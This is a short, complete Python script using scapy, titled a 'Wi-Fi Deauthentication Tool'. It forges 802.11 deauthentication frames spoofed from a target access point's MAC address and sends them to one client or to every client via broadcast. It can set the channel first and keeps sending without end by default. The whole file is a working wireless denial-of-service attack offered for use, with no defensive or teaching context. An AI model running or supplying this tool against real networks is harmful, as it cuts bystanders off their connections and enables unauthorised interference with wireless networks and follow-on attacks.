#!/usr/bin/env python3
import argparse
import subprocess
import sys
import time
from scapy.all import *

def set_channel(iface, channel):
    subprocess.run(['iwconfig', iface, 'channel', str(channel)], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

def deauth(iface, bssid, client, count, interval, channel):
    if channel:
        set_channel(iface, channel)
    pkt = RadioTap() / Dot11(addr1=client, addr2=bssid, addr3=bssid) / Dot11Deauth(reason=7)
    sent = 0
    try:
        if count == 0:
            while True:
                sendp(pkt, iface=iface, verbose=False)
                sent += 1
                print(f'Packets sent: {sent}', end='\r')
                time.sleep(interval)
        else:
            for _ in range(count):
                sendp(pkt, iface=iface, verbose=False)
                sent += 1
                print(f'Packets sent: {sent}', end='\r')
                time.sleep(interval)
    except KeyboardInterrupt:
        print('\nStopped.')
    print(f'\nTotal deauth packets sent: {sent}')

if __name__ == '__main__':
    parser = argparse.ArgumentParser(description='Wi-Fi Deauthentication Tool')
    parser.add_argument('-i', '--interface', required=True, help='Monitor mode interface')
    parser.add_argument('-b', '--bssid', required=True, help='Target AP MAC address')
    parser.add_argument('-c', '--client', default='ff:ff:ff:ff:ff:ff', help='Target client MAC (default: broadcast)')
    parser.add_argument('-n', '--count', type=int, default=0, help='Number of packets (0 for infinite)')
    parser.add_argument('-t', '--interval', type=float, default=0.1, help='Interval between packets (seconds)')
    parser.add_argument('--channel', type=int, help='Set channel before attack')
    args = parser.parse_args()
    deauth(args.interface, args.bssid, args.client, args.count, args.interval, args.channel)
